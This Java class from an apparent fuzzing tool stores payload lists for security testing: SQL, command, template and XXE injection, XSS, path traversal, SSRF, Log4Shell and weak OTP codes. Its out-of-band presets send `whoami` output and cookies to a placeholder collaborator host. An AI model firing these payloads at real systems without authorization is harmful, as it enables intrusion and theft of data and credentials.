package paramstorm.core;

import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;

/**
 * Manages payload groups: enable/disable per group, add/remove payloads in a group.
 * Each group is a LinkedHashSet so it de-duplicates while keeping insertion order.
 */
public final class PayloadStore {

    private final Map<String, Set<String>> groups = new LinkedHashMap<>();
    private final Map<String, Boolean> enabled = new LinkedHashMap<>();
    /** Names of OOB (Collaborator) groups — kept out of normal fuzzing, shown separately. */
    private final Set<String> oobNames = new LinkedHashSet<>();

    /**
     * Full payload taxonomy (FuzzDB + SecLists + PayloadsAllTheThings + HandleSessionMax).
     * Only "Special chars" and "SQL Injection" are enabled by default so the first run
     * stays small; enable the rest from the Payloads sidebar as needed.
     *
     * <p>Note: removing a param is {@link MutationType#REMOVE}, generated for every param,
     * so it is not a payload here.
     */
    public static PayloadStore withDefaults() {
        PayloadStore s = new PayloadStore();

        // SecLists Fuzzing/special-chars.txt - 32 chars
        s.addGroup("Special chars", List.of(
                "~", "!", "@", "#", "$", "%", "^", "&", "*", "(", ")", "-", "_", "+", "=",
                "{", "}", "[", "]", "|", "\\", "`", ",", ".", "/", "?", ";", ":", "'", "\"", "<", ">"));

        s.addGroup("SQL Injection", List.of(
                "'", "\"", "`", "\\", "#", "*", "%", ";", "-- -", "/*", "*/",
                "''", "\"\"", "'||'", "'+'", "'-'", "\"||\"", "\"+\"", "\"-\"",
                "' OR '1'='1", "' OR '1'='2", "\" OR \"1\"=\"1", "') OR ('1'='1", "')) OR (('1'='1",
                "\") OR (\"1\"=\"1", "' OR 1=1-- -", "' OR 1=1#", "1 OR 1=1", "1) OR (1=1", "-1 OR 1=1",
                "1 AND 1=1", "1 AND 1=2", "1' AND '1'='1", "1' AND '1'='2",
                "1 ORDER BY 1-- -", "1 ORDER BY 100-- -",
                "' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -", "' UNION SELECT NULL,NULL,NULL-- -",
                "'||(SELECT 1)||'", "' || (SELECT 1 FROM dual)-- -",
                "'/**/OR/**/1=1-- -", "'%09OR%091=1-- -",
                "1;SELECT 1", "1'; SELECT 1-- -", "admin'-- -", "admin' #",
                "' AND SLEEP(5)-- -", "1 AND SLEEP(5)", "1 AND (SELECT 1 FROM (SELECT SLEEP(5))a)",
                "';WAITFOR DELAY '0:0:5'--", "'; WAITFOR DELAY '0:0:5'-- -", "1; WAITFOR DELAY '0:0:5'",
                "' AND pg_sleep(5)-- -", "1 AND 1=(SELECT 1 FROM pg_sleep(5))",
                "'||DBMS_PIPE.RECEIVE_MESSAGE('a',5)||'",
                "' AND extractvalue(1,concat(0x7e,version()))-- -",
                "%27", "%22", "%5c%27", "1%27%20OR%20%271%27%3D%271",
                "\u00bf'", "\u00b1'", "\uff0f"));

        s.addGroup("OS/Command Injection", List.of(
                ";", "&", "&&", "|", "||", "`id`", "$(id)", "${IFS}",
                ";id", "|id", "||id", "&&id", "&id&", ";id;", "\nid", "%0aid", "%0a id %0a",
                "|whoami", "&&whoami", "||whoami", "& whoami",
                ";sleep 5", ";sleep 5 #", "&&sleep 5 #", "|sleep 5 #", "$(sleep 5)", "`sleep 5`",
                "&ls||id;id&", "`ls||id;id`", "$(cat /etc/passwd)", "${IFS}id", ";${IFS}sleep${IFS}5",
                "; ping -c 5 127.0.0.1 #", "| ping -n 5 127.0.0.1", "& timeout /t 5",
                "| type C:\\windows\\win.ini", "'; sleep 5 #", "\"; sleep 5 #", "a);id;(", "a'||id||'"));

        s.addGroup("Code/Template (SSTI)", List.of(
                "${7*7}", "#{7*7}", "{{7*7}}", "%{7*7}", "<%= 7*7 %>", "^", "$()", "{{config}}",
                "*{7*7}", "~{7*7}", "@(7*7)", "[=7*7]", "{%7*7%}", "${=7*7}", "<?php echo 7*7 ?>",
                "#set($x = 7*7)$x", "{{7*'7'}}", "{{1337*1337}}", "${1337*1337}", "{{=7*7}}",
                "{7*7}", "[[7*7]]", "[[${7*7}]]", "{{self}}", "${{7*7}}",
                "{{'a'.upper()}}", "${\"a\".toUpperCase()}", "<#assign x=7*7>${x}", "a{*comment*}b"));

        s.addGroup("LDAP", List.of(
                "*", "(", ")", "&", "|", ")(cn=*", "*)(uid=*", "*)(|(uid=*"));

        s.addGroup("XPath / XQuery", List.of(
                "' or '1'='1", "' or 1=1 or ''='", "substring(//user/password,1,1)='a",
                "count(/*)=1", "concat('a','b')", "'", ";", "-- -", "/*", "*/"));

        s.addGroup("Path Traversal / LFI", List.of(
                "../", "..\\", "....//", "%2e%2e%2f", "..%00/",
                "/../", "/..\\", "/..\\/", "/..././", "/....//", "/..;/",
                "../../etc/passwd", "../../../../etc/passwd", "../../../../../../../../etc/passwd",
                "..%2f..%2f..%2fetc%2fpasswd", "..%252f..%252fetc%252fpasswd",
                "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "%2e%2e/%2e%2e/etc/passwd",
                "....//....//....//etc/passwd", "..././..././..././etc/passwd",
                "..%c0%af..%c0%afetc%c0%afpasswd", "..%5c..%5cwindows%5cwin.ini",
                "/etc/passwd", "/etc/passwd%00", "../../../../etc/passwd%00.png",
                "c:\\windows\\win.ini", "C:/windows/win.ini", "..\\..\\windows\\win.ini",
                "\\\\localhost\\c$\\windows\\win.ini", "file:///etc/passwd",
                "php://filter/convert.base64-encode/resource=index.php",
                "/proc/self/environ", "/proc/self/cmdline", "../../WEB-INF/web.xml", "/WEB-INF/web.xml",
                ".", "..", "./"));

        s.addGroup("Null byte", List.of(
                "%00", "\\x00", "\\u0000", "%2500", "..%00/"));

        s.addGroup("CRLF / Header Injection", List.of(
                "%0d", "%0a", "%0d%0a", "%23%0d%0a", "%250d%250a", "\\r\\n", "%09",
                "%0d%0aSet-Cookie:x=1"));

        s.addGroup("XSS probe", List.of(
                "<svg onload=1>", "\"><img src=x onerror=1>", "'\"><script>",
                "<script>alert(1)</script>", "\"><svg onload=alert(1)>", "`", "javascript:",
                "<svg/onload=alert(1)>", "\"><img src=x onerror=alert(1)>",
                "</textarea><svg/onload=alert(1)>", "javascript:alert(1)",
                "'\"><script>alert(1)</script>", "<img src=x onerror=alert(document.domain)>",
                "<body onload=alert(1)>", "<details open ontoggle=alert(1)>",
                "<iframe src=javascript:alert(1)>", "<input autofocus onfocus=alert(1)>",
                "<a href=javascript:alert(1)>x</a>", "\"onmouseover=\"alert(1)",
                "';alert(1);//", "\";alert(1);//", "${alert(1)}",
                "{{constructor.constructor('alert(1)')()}}",
                "<svg><animate onbegin=alert(1) attributeName=x>",
                "%3Csvg%2Fonload%3Dalert(1)%3E", "&lt;svg/onload=alert(1)&gt;",
                "<scr<script>ipt>alert(1)</scr</script>ipt>",
                "data:text/html,<script>alert(1)</script>", "xss\"'<>`=;"));

        s.addGroup("Shellcode/format markers", List.of(
                "\\x", "\\u", "%u", "%n", "%s%s%s", "%x%x%x", "%99999999999s"));

        s.addGroup("Big / edge strings", List.of(
                "A".repeat(1024),
                "%c0%ae%c0%ae/",
                "\ud83d\ude00",
                "-1", "0", "2147483648", "-2147483649", "1e309",
                "true", "false", "null",
                ""));

        // ----- Extra groups (adapted from HandleSessionMax) -----

        s.addGroup("Core value fuzzing", List.of(
                "null", "true", "false", "1", "0", "-1", "",
                "undefined", "NaN", "Infinity", "-Infinity", "[]", "{}", " ", "\n",
                "None", "nil", "NULL", "(null)", "0.0", "00", "01", "1.0", "+1",
                "'-- ", "\"-- \"", "{0}", "/0", "!0", ":1}", "{'}"));

        s.addGroup("Type confusion (JSON)", List.of(
                "[1]", "[\"1\"]", "[null]", "[[]]", "[{}]", "{\"a\":1}", "{\"$type\":\"x\"}",
                "\"1\"", "\"true\"", "\"null\"", "1.5", "-0", "1e2", "0x10", "true ", " 1",
                "[1,2]", "{\"id\":1,\"id\":2}", "{\"\":\"\"}", "{\"__proto__\":null}"));

        s.addGroup("Auth / IDOR values", List.of(
                "0", "1", "2", "-1", "1000", "99999999", "00000000-0000-0000-0000-000000000000",
                "admin", "administrator", "root", "system", "superuser", "guest", "test", "me", "self", "current",
                "*", "all", "../1", "1,2", "1;2", "1%00", "1.json",
                "ADMIN", "Admin", "admin ", " admin", "admin%00", "admin@localhost", "isAdmin"));

        s.addGroup("NoSQL injection", List.of(
                "'&&1&&'z", "'&&0&&'z", "'||'",
                "{\"$ne\":\"invalid\"}", "{\"$ne\":null}", "{\"$gt\":\"\"}", "{\"$regex\":\".*\"}",
                "{\"$exists\":true}", "{\"$in\":[\"admin\",\"root\"]}", "{\"$nin\":[]}", "{\"$where\":\"1==1\"}",
                "{\"$where\":\"sleep(5000)\"}", "{\"$gt\":-1}", "{\"$lt\":99999999}", "{\"$regex\":\"^a\"}",
                "' || '1'=='1", "'; return true; var x='", "[$ne]=1", "[$regex]=.*", "[$gt]="));

        s.addGroup("Prototype pollution (JSON)", List.of(
                "{\"__proto__\":{\"isAdmin\":true}}", "{\"__proto__\":{\"admin\":true}}",
                "{\"__proto__\":{\"role\":\"admin\"}}", "{\"__proto__\":{\"status\":510}}",
                "{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}",
                "{\"__proto__\":{\"json spaces\":\"ppscan\"}}",
                "__proto__[isAdmin]=true", "constructor[prototype][isAdmin]=true"));

        s.addGroup("SSRF schemes", List.of(
                "http://127.0.0.1/", "http://localhost/", "http://169.254.169.254/latest/meta-data/",
                "file:///etc/passwd", "gopher://127.0.0.1:80/_GET / HTTP/1.1",
                "dict://127.0.0.1:11211/", "http://0.0.0.0/", "http://127.1/", "http://2130706433/",
                "http://0x7f000001/", "http://[::1]/", "http://[::ffff:127.0.0.1]/",
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "http://metadata.google.internal/computeMetadata/v1/",
                "http://example.com@127.0.0.1/", "http://127.0.0.1#@example.com/", "//127.0.0.1/",
                // allowlist bypass: put the allowed domain after '#'/%23 (fragment) or before '@' (userinfo).
                // Replace ALLOWED with the target's whitelisted domain (e.g. systemlog.org).
                "http://127.1/flag.html%23ALLOWED/", "http://127.0.0.1/%23ALLOWED",
                "http://127.0.0.1%23ALLOWED", "http://127.0.0.1#ALLOWED",
                "http://127.0.0.1:80/path%23ALLOWED/", "http://127.0.0.1%23@ALLOWED/",
                "http://ALLOWED@127.0.0.1/", "http://ALLOWED@127.1/",
                "http://127.0.0.1.ALLOWED/", "http://ALLOWED.127.0.0.1.nip.io/",
                // numeric / short-form host obfuscation
                "http://0177.0.0.1/", "http://0x7f.0.0.1/", "http://127.0.1/"));

        s.addGroup("XXE / XML", List.of(
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>",
                "<!DOCTYPE r [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>",
                "<f xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"file:///etc/passwd\"/></f>",
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe SYSTEM \"http://127.0.0.1/\">]><r>&xxe;</r>",
                "<![CDATA[<script>alert(1)</script>]]>"));

        s.addGroup("Open redirect", List.of(
                "//example.com", "https://example.com", "/\\example.com", "\\\\example.com",
                "///example.com", "https:example.com", "/%09/example.com", "/%2f%2fexample.com",
                "https://example.com@trusted.test", "https://trusted.test.example.com",
                "javascript:alert(1)", "//google.com%2f@example.com"));

        s.addGroup("Log4Shell / EL / OGNL", List.of(
                "${jndi:ldap://example.com/a}", "${jndi:dns://example.com/a}",
                "${${lower:j}ndi:ldap://example.com/a}",
                "${${::-j}${::-n}${::-d}${::-i}:ldap://example.com/a}",
                "${env:PATH}", "${sys:java.version}", "%{7*7}", "${7*7}", "#{7*7}",
                "${T(java.lang.System).getenv()}", "T(java.lang.Runtime)"));

        s.addGroup("Numeric edge cases", List.of(
                "-10", "-0.1", "-2147483648", "-2147483649", "2147483647", "2147483648",
                "4294967295", "4294967296", "9223372036854775807", "9223372036854775808",
                "18446744073709551615", "1e+96", "1.79769313486e+308", "1.0e4096",
                "1/0", "1.0.1", "1,,0", "--10", "0x9", "0b1010",
                "127", "128", "255", "256", "32767", "32768", "65535", "65536",
                "0.1+0.2", "1e1000", "0e1", "1_000", "01", "007", "+0", "-0.0"));

        s.addGroup("Format string / CSV", List.of(
                "%s", "%x", "%n", "%d", "%p", "%s%s%s%s%s%s%s%s%s%s", "%x%x%x%x",
                "%.9999999d", "%99999999s", "{0}{1}{2}", "%1$s",
                "=1+1", "+1+1", "-1+1", "@SUM(1+1)", "=cmd|' /C calc'!A0",
                "=HYPERLINK(\"http://example.com\",\"x\")", "\t=1+1", ";=1+1", "'=1+1"));

        s.addGroup("Unicode / special bytes", List.of(
                "\u0000", "\u0001", "\u001b", "\u007f",
                "\u200b", "\u200d", "\u202e", "\ufeff", "\uffff", "\ufffd",
                "\u0130", "\u0131", "\u017f", "\u212a",
                "\uff1c", "\uff1e", "\uff07", "\uff02", "\u2018", "\u2019",
                "\u201c", "\u201d", "\u00a0", "\u00c5", "\ud83d\ude00", "\u4e2d\u6587",
                "%c0%ae", "%c0%af", "%e0%80%af", "%f0%80%80%af", "%ef%bc%9c"));

        // OTP / PIN testing: known weak/default codes, empty/null, wildcard masks,
        // type-juggling, NoSQL operators, null-byte/encoding tricks (not brute force).
        s.addGroup("OTP / PIN testing", List.of(
                "", " ", "null", "nil", "None", "undefined",
                "000000", "111111", "123456", "654321", "121212", "123123",
                "0000", "1111", "1234", "00000000",
                "*", "******", "%", ".*", "######", "?",
                "0", "-0", "1", "-1", "true", "false", "[]", "{}", "[0]",
                "[\"000000\"]", "[\"000000\",\"111111\"]",
                "{\"$ne\":\"\"}", "{\"$ne\":null}", "{\"$gt\":\"\"}", "{\"$regex\":\".*\"}",
                "{\"$exists\":true}", "[$ne]=", "[$regex]=.*",
                "\\u0000", "\\x00", "%00", "000000%00", "000000\\n",
                " 000000", "000000 ", "+000000", "0x0",
                "999999999999", "00000000000000000000"));

        // ----- OOB presets (Burp Collaborator): every payload embeds the OOBHOST placeholder,
        // replaced by a unique collaborator domain at fuzz time. Shown in a separate OOB section.
        s.addOobGroup("OOB · SSRF", List.of(
                "http://OOBHOST/", "//OOBHOST/", "https://OOBHOST/", "http://OOBHOST",
                "gopher://OOBHOST/", "dict://OOBHOST/", "ftp://OOBHOST/"));
        s.addOobGroup("OOB · Log4Shell / JNDI", List.of(
                "${jndi:ldap://OOBHOST/a}", "${jndi:dns://OOBHOST/a}", "${jndi:rmi://OOBHOST/a}",
                "${${lower:j}ndi:ldap://OOBHOST/a}", "${jndi:ldap://OOBHOST}"));
        s.addOobGroup("OOB · Command Injection", List.of(
                ";nslookup OOBHOST;", "|nslookup OOBHOST", "$(nslookup OOBHOST)", "`nslookup OOBHOST`",
                ";curl http://OOBHOST;", "|curl http://OOBHOST", "; wget http://OOBHOST",
                "& ping -n 1 OOBHOST", "; ping -c 1 OOBHOST",
                // Exfil: command output becomes a subdomain in the DNS lookup (read it in the interaction).
                "|| nslookup `whoami`.OOBHOST ||", "& nslookup `whoami`.OOBHOST &",
                "; nslookup `whoami`.OOBHOST ;", "`nslookup \\`whoami\\`.OOBHOST`",
                "$(nslookup $(whoami).OOBHOST)"));
        s.addOobGroup("OOB · XXE", List.of(
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"http://OOBHOST/\">]><r>&x;</r>",
                "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % p SYSTEM \"http://OOBHOST/x.dtd\"> %p;]><r/>"));
        s.addOobGroup("OOB · Blind SQLi", List.of(
                "'; EXEC master..xp_dirtree '\\\\OOBHOST\\a';-- -",
                "' UNION SELECT LOAD_FILE('\\\\OOBHOST\\a')-- -",
                "' UNION SELECT UTL_HTTP.request('http://OOBHOST') FROM dual-- -",
                "' UNION SELECT UTL_INADDR.get_host_address('OOBHOST') FROM dual-- -",
                "'; COPY (SELECT 1) TO PROGRAM 'nslookup OOBHOST';-- -"));
        s.addOobGroup("OOB · Blind XSS", List.of(
                "\"><script src=//OOBHOST></script>", "<script src=//OOBHOST></script>",
                "<img src=//OOBHOST>", "\"><img src=x onerror=this.src='//OOBHOST/'+document.cookie>",
                "javascript:fetch('//OOBHOST')"));

        // All presets (normal + OOB) enabled by default; addGroup/addOobGroup already set them on.
        // OOB presets only actually fire when the OOB toggle is on in Settings.
        return s;
    }

    public void addGroup(String name, List<String> payloads) {
        groups.put(name, new LinkedHashSet<>(payloads));
        enabled.put(name, true);
    }

    /** Add an OOB (Collaborator) group — payloads contain the OOBHOST placeholder. */
    public void addOobGroup(String name, List<String> templates) {
        addGroup(name, templates);
        oobNames.add(name);
    }

    public boolean isOobGroup(String name) {
        return oobNames.contains(name);
    }

    public void setGroupEnabled(String name, boolean on) {
        if (groups.containsKey(name)) {
            enabled.put(name, on);
        }
    }

    public boolean isGroupEnabled(String name) {
        return Boolean.TRUE.equals(enabled.get(name));
    }

    /** Payloads of a group, in insertion order. Unknown group -> empty list. */
    public List<String> payloadsOf(String name) {
        Set<String> set = groups.get(name);
        return set == null ? List.of() : new ArrayList<>(set);
    }

    /** Add a payload to a group; duplicates are ignored. */
    public void addPayload(String name, String payload) {
        Set<String> set = groups.get(name);
        if (set != null) {
            set.add(payload);
        }
    }

    public void removePayload(String name, String payload) {
        Set<String> set = groups.get(name);
        if (set != null) {
            set.remove(payload);
        }
    }

    public void removeGroup(String name) {
        groups.remove(name);
        enabled.remove(name);
    }

    /** All payloads of enabled NORMAL (non-OOB) groups, de-duplicated, in order. */
    public List<String> activePayloads() {
        Set<String> out = new LinkedHashSet<>();
        for (Map.Entry<String, Set<String>> e : groups.entrySet()) {
            if (!isOobGroup(e.getKey()) && isGroupEnabled(e.getKey())) {
                out.addAll(e.getValue());
            }
        }
        return new ArrayList<>(out);
    }

    /** Templates (with OOBHOST) of enabled OOB groups, de-duplicated, in order. */
    public List<String> activeOobTemplates() {
        Set<String> out = new LinkedHashSet<>();
        for (String name : oobNames) {
            if (isGroupEnabled(name)) {
                out.addAll(groups.get(name));
            }
        }
        return new ArrayList<>(out);
    }

    /** Normal (non-OOB) group names. */
    public List<String> groupNames() {
        List<String> out = new ArrayList<>();
        for (String name : groups.keySet()) {
            if (!isOobGroup(name)) {
                out.add(name);
            }
        }
        return out;
    }

    /** OOB (Collaborator) group names. */
    public List<String> oobGroupNames() {
        return new ArrayList<>(oobNames);
    }
}
